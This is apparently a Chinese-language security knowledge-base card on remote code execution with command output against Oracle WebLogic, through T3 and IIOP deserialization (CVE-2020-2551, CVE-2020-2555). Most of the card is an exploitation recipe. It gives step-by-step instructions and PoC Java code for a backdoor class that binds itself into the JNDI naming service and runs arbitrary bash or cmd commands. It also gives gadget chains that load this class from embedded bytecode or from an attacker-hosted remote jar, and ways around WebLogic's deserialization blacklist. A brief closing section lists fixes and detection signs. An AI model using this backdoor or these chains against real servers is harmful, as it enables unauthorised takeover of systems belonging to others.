---
id: web-java-component-weblogic-t3-iiop-rebind-remoteimpl-getserverlocation-echo
title: WebLogic T3/IIOP 反序列化有回显 exp：加载恶意类并 rebind RemoteImpl(ClusterMasterRemote)，lookup 后调 getServerLocation 执行命令回显；T3 受黑名单约束，IIOP(CVE-2020-2551) 无黑名单
type: scenario
domain: web
path: web/java/component/weblogic
technique: weblogic-t3-iiop-rebind-remoteimpl-getserverlocation-echo
tags:
- weblogic
- java
- deserialization
- t3
- iiop
- rmi
- jndi
- echo
- classloader
- cve-2020-2551
- cve-2020-2555
cve:
- CVE-2020-2551
- CVE-2020-2555
severity: critical
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1200
  verified_at: '2026-12-14T00:38:01+08:00'
  notes: 已对照原文全文与17张图片核对：T3黑名单拦截、DefiningClassLoader与URLClassLoader加载、CVE-2020-2555 T3回显、CVE-2020-2551 IIOP无黑名单rebind、getServerLocation回显链均与原文一致；已修正PoC中invoke参数与isLinux判定两处笔误及版本结论表述；未在本机复跑
url: /docs/web/java/component/weblogic/web-java-component-weblogic-t3-iiop-rebind-remoteimpl-getserverlocation-echo/
draft: false
kb_aliases:
- WebLogic 有回显 exp
- weblogic_cmd 回显方案
- rebind RemoteImpl
- ClusterMasterRemote getServerLocation
- showmecode 前缀
- URLClassLoader 远程 jar 加载
- DefiningClassLoader 黑名单
- IIOP 无黑名单回显
---

## 一句话结论

WebLogic 反序列化要做到有回显，可让服务端先加载一个攻击者提供的类，并把其实例 `rebind` 到 JNDI 命名服务（如绑定名 `aaaaaaaa`）；攻击端随后 lookup 该远程对象、调用其 `getServerLocation("showmecode"+命令)`，由服务端 `ProcessBuilder` 执行命令并把输出作为 RMI 返回值带回。投递路径上，T3 需要 `DefiningClassLoader`（字节码内嵌）或 `URLClassLoader`（远程 jar 无落地）加载恶意类，且受 `WeblogicObjectInputFilter` 黑名单限制（12.1.4 已拉黑 `DefiningClassLoader`），可换用 CVE-2020-2555 等不在黑名单的 gadget；IIOP 路径（CVE-2020-2551）不经 T3 黑名单，可用 commons-collections/2555 gadget 直接 rebind，是更通用的回显方案。

## 原理

- **为什么必须绑定实例**：Java 反序列化只传递对象状态，不传类的代码与结构；服务端没有攻击者的类就无法执行自定义逻辑。因此先通过反序列化链调用 `defineClass` 或 `URLClassLoader.loadClass` 把恶意类带进目标 JVM，再执行其 `rebind` 把一个远程对象实例注册进命名服务；攻击端 lookup 拿到远程引用后调用方法，命令与输出经 RMI 参数/返回值往返，即实现回显。
- **远程对象接口**：恶意类必须 `implements ClusterMasterRemote`（WebLogic 的 RMI 远程接口），提供 `setServerLocation(String, String)` 与 `getServerLocation(String cmd)`。`getServerLocation` 用 `"showmecode"` 前缀做调用约定，`cmd.substring(10)` 取出真实命令，按 `os.name` 选择 `/bin/bash -c` 或 `cmd.exe /c`，`ProcessBuilder` 执行并读取 stdout 返回；异常信息也作为返回值，便于调试。
- **T3 传统路径（DefiningClassLoader）**：commons-collections Transformer 链 `ConstantTransformer(DefiningClassLoader.class)` → `getDeclaredConstructor/newInstance` → `defineClass(className, clsData)` → `getMethod("main").invoke(bootArgs)`，把内嵌字节码定义成类并执行其 `main`，在 `main` 里 `new InitialContext().rebind("aaaaaaaa", new RemoteImpl())`。`org.mozilla.classfile.DefiningClassLoader.defineClass` 直接调用 `super.defineClass(name, bytes, 0, len)`。
- **黑名单拦截**：WebLogic 的 `InboundMsgAbbrev.ServerChannelInputStream.resolveClass` 在类解析时调用 `checkLegacyBlacklistIfNeeded`，命中 `WeblogicObjectInputFilter` 黑名单（如 `org.mozilla.classfile.DefiningClassLoader`、`org.apache.commons.collections.*`、repackaged Spring 等）即抛 `InvalidClassException: filter status: REJECTED`，反序列化终止。12.1.4 实测 DefiningClassLoader 已被拉黑，传统 T3 回显工具失效。
- **URLClassLoader 变体**：改用 `ChainedExtractor`/`ReflectionExtractor` gadget 依次反射 `URLClassLoader` 构造器（`new URL[]{new URL(远程 jar)}`）→ `loadClass(className)` → `getMethod("test")` → `invoke`，由远程 jar 中类的 `test()` 执行 rebind；jar 由攻击端 HTTP 提供，服务端无文件落地。该路线仍受 T3 黑名单按类名拦截 gadget 的限制。
- **T3 回显（CVE-2020-2555）**：Coherence 的 `LimitFilter/ChainedExtractor` gadget 不在旧黑名单，可用 `BadAttributeValueExpException` 包裹后经 T3 发送，触发同样的类加载与 rebind；12.x 上可成功安装实例（原文控制台可见 12c 绑定，工具实测 12.2.1.4 成功），10.3.6 因缺少 Coherence gadget 类而失败。
- **IIOP 回显（CVE-2020-2551）**：IIOP 反序列化不经过 T3 的 `WeblogicObjectInputFilter` 黑名单，可用 commons-collections gadget 在 IIOP `rebind` 时触发恶意类加载；因此 10/12 均可通用地绑定 `RemoteImpl`，再 lookup 执行命令。这也解释了工具为何分「检测/安装/卸载实例」三步：先 lookup 判断是否已安装，未安装则发 gadget 安装，已安装则直接调用回显。
- **为何成立（本质）**：把「反序列化代码执行」转化为「命名服务里一个可远程调用的对象」，命令执行与回显都发生在后续正常 RMI 调用中，绕开了单次请求无回显的限制；同时 T3 黑名单只拦反序列化时的类解析，拦不住已注册进 JNDI 的对象方法调用。

## 触发条件

- 目标 WebLogic 存在可用反序列化入口：T3（默认 7001）或 IIOP（CVE-2020-2551，`/bea_wls_internal/iiop` 等）。
- 目标 classpath 有可用 gadget（CommonsCollections 或 Coherence 2555）；T3 路径还要求 gadget 相关类不在 `WeblogicObjectInputFilter` 黑名单。
- 攻击端能提供远程 jar（URLClassLoader 路线）或把字节码嵌入序列化数据（DefiningClassLoader 路线）。
- 目标命名服务允许 rebind（未鉴权或已有会话），且攻击端能 lookup 绑定对象（IIOP/RMI 可达，NAT 场景需修 IOR，见关联卡）。
- 目标 JVM 可加载 `ClusterMasterRemote` 接口（WebLogic 自带）。

## 利用步骤

1. 编写 `RemoteImpl implements ClusterMasterRemote`：`getServerLocation` 判断 `"showmecode"` 前缀后取命令，按操作系统用 bash/cmd 执行并返回输出；`test()` 中 `new InitialContext().rebind("aaaaaaaa", new RemoteImpl())`。
2. 把类编译为 jar（URLClassLoader 路线，放攻击端 HTTP）或导出字节码（DefiningClassLoader 路线）。
3. 构造投递 gadget：T3 用 CC Transformer 链（DefiningClassLoader）或 CVE-2020-2555 LimitFilter 链；IIOP 用 CC/2555 gadget 经 `InitialContext.rebind` 发送。
4. 发送前先 lookup 绑定名检查实例是否已安装；未安装则发送 gadget 安装，并再次 lookup 确认（工具输出「该服务器已经成功安装实例」）。
5. lookup 得到 `ClusterMasterRemote`，调用 `getServerLocation("showmecode"+command)` 获取命令输出。
6. 需要清理时发送解除绑定的反序列化 payload（工具提供卸载实例功能）。

## PoC

恶意远程对象（原文 RemoteImpl 核心）：

```java
public class RemoteImpl implements ClusterMasterRemote {
    @Override
    public void setServerLocation(String cmd, String args) throws RemoteException { }
    public static void test() throws NamingException {
        RemoteImpl remote = new RemoteImpl();
        Context ctx = new InitialContext();
        ctx.rebind("aaaaaaaa", remote);
        System.out.println("installed");
    }
    @Override
    public String getServerLocation(String cmd) throws RemoteException {
        try {
            if (cmd.startsWith("showmecode")) { cmd = cmd.substring(10); }
            boolean isLinux = true;
            String osTyp = System.getProperty("os.name");
            if (osTyp != null && osTyp.toLowerCase().contains("win")) { isLinux = false; }
            List<String> cmds = new ArrayList<>();
            if (isLinux) { cmds.add("/bin/bash"); cmds.add("-c"); }
            else { cmds.add("cmd.exe"); cmds.add("/c"); }
            cmds.add(cmd);
            Process p = new ProcessBuilder(cmds).redirectErrorStream(true).start();
            BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
            StringBuilder sb = new StringBuilder(); String line;
            while ((line = br.readLine()) != null) { sb.append(line).append("\n"); }
            return sb.toString();
        } catch (Exception e) { return e.getMessage(); }
    }
}
```

T3 投递（DefiningClassLoader Transformer 链）：

```java
new ConstantTransformer(DefiningClassLoader.class),
new InvokerTransformer("getDeclaredConstructor", new Class[]{Class[].class}, new Object[]{new Class[0]}),
new InvokerTransformer("newInstance", new Class[]{Object[].class}, new Object[]{new Object[0]}),
new InvokerTransformer("defineClass", new Class[]{String.class, byte[].class}, new Object[]{className, clsData}),
new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"main", new Class[]{String[].class}}),
new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, new Object[]{bootArgs}}),
new ConstantTransformer(new HashSet())
```

URLClassLoader 变体（ChainedExtractor 反射链，远程 jar）：

```java
new ReflectionExtractor("getConstructor", new Object[]{new Class[]{URL[].class}}),
new ReflectionExtractor("newInstance", new Object[]{new Object[]{new URL[]{new URL(remoteClassPath)}}}),
new ReflectionExtractor("loadClass", new Object[]{className}),
new ReflectionExtractor("getMethod", new Object[]{"test", new Class[]{}}),
new ReflectionExtractor("invoke", new Object[]{null, new Object[]{}})
```

回显调用：

```java
ClusterMasterRemote remoteCode = (ClusterMasterRemote) initialContext.lookup("aaaaaaaa");
String out = remoteCode.getServerLocation("showmecode" + command);
```

## 变体与关联

- **变体**：类加载原语可换 `TemplatesImpl`、BCEL `Utility.encode`+`loadClass`、CVE-2020-14644 `RemoteConstructor` 等；字节码内嵌 vs 远程 jar 无落地可按出网条件选择。
- **变体**：T3 黑名单绕过可用 CVE-2020-2555/2883 等新 gadget；IIOP 则是绕开整个 T3 过滤链的新入口（CVE-2020-2551），两者可组合。
- **关联**：[[web-java-component-weblogic-cve-2020-2551-iiop-echo-rce]]（工具级 ECHO 模式实测）、[[web-java-component-weblogic-cve-2020-2551-iiop-bind-any-deserialization]]（IIOP bind_any 反序列化入口与 JNDI 注入细节）、[[web-java-component-weblogic-cve-2020-2555-coherence-limitfilter-chainedextractor-t3]]（本卡 T3 投递可用的 2555 gadget）、[[web-java-component-weblogic-cve-2020-14644-remoteconstructor-defineclass-rce]]（另一种 defineClass 原语）、[[web-java-component-weblogic-iiop-nat-giop-javassist-src-bypass]]（NAT 场景修 IOR 使 lookup 可达）。
- **边界**：黑名单随补丁更新，12.1.4 已拉黑 `DefiningClassLoader` 与 commons-collections 类；绑定名、类名、gadget 字段随版本变化；目标禁用 T3/IIOP 或启用 JEP290 过滤时失效。

## 检测与防御

- **修复**：及时打 Oracle CPU；关闭或限制 T3/IIOP 端点到可信来源；启用 JEP290 反序列化过滤并维护类白名单（WebLogic 的 `WeblogicObjectInputFilter` 黑名单只是过渡措施）。
- **检测**：JNDI 树出现陌生绑定名（如 `aaaaaaaa`、随机字符串）与陌生类（如 `RemoteImpl`）；WebLogic 日志出现 `filter status: REJECTED`、`ClassNotFoundException`、异常 rebind；服务端从外部地址下载 jar（URLClassLoader 路线）或发起异常 RMI/IIOP 连接。
- **加固**：限制服务端出网；对 JNDI rebind/lookup 审计；监控 `ProcessBuilder`/`Runtime.exec` 子进程；定期清理异常 JNDI 绑定。
